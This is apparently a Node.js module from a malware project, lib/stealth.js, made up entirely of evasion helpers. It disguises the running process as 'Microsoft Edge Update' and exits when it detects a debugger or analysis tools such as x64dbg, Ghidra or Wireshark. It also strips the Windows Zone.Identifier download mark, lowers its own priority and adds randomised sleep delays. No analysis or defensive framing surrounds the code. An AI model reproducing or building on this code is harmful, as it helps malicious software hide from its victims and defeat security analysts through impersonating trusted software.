// language: Node.js, file: lib/stealth.js
// *evasion helpers — process title, argv scrub, anti-debug, sleep jitter, console detach*

'use strict';
const os = require('os');
const fs = require('fs');
const path = require('path');
const { execSync } = require('child_process');

const P = process.platform;

function scrubArgv() {
  try {
    process.title = P === 'win32' ? 'Microsoft Edge Update' : 'msedge-update';
  } catch {}
  try {
    if (process.argv.length > 1) {
      process.argv[1] = P === 'win32' ? 'msedgeupdate' : 'msedge-update';
    }
  } catch {}
}

function detachConsole() {
  if (P === 'win32') {
    try {
      // rely on windowsHide + spawn flags upstream
    } catch {}
  }
}

function antiDebug() {
  const t0 = Date.now();
  for (let i = 0; i < 100000; i++) Math.sqrt(i);
  const dt = Date.now() - t0;
  if (dt > 80) return true;

  if (process.env.NODE_OPTIONS && /inspect|debug/.test(process.env.NODE_OPTIONS)) return true;
  if (process.execArgv.some(a => /inspect|debug/.test(a))) return true;

  if (P === 'win32') {
    try {
      const ppid = process.ppid;
      const out = execSync(`wmic process where processid=${ppid} get name`, {
        encoding: 'utf8', windowsHide: true, timeout: 3000,
      }).toLowerCase();
      if (/ollydbg|x64dbg|windbg|ida|ghidra|processhacker|procmon|fiddler|wireshark/.test(out)) return true;
    } catch {}
  }
  return false;
}

function jitterSleep(baseMs = 1500, spread = 2500) {
  const ms = baseMs + Math.floor(Math.random() * spread);
  return new Promise(r => setTimeout(r, ms));
}

function dropZoneId(fp) {
  if (P !== 'win32') return;
  try {
    const ads = fp + ':Zone.Identifier';
    if (fs.existsSync(ads)) fs.unlinkSync(ads);
  } catch {}
}

function lowPrioritySelf() {
  try {
    if (P === 'win32') {
      execSync(`wmic process where processid=${process.pid} CALL setpriority "below normal"`, {
        stdio: 'ignore', windowsHide: true,
      });
    } else {
      execSync(`renice -n 12 -p ${process.pid} 2>/dev/null || true`, { stdio: 'ignore' });
    }
  } catch {}
}

function applyStealth() {
  scrubArgv();
  detachConsole();
  lowPrioritySelf();
  if (antiDebug()) {
    process.exit(0);
  }
}

module.exports = { applyStealth, antiDebug, jitterSleep, dropZoneId, scrubArgv, lowPrioritySelf };
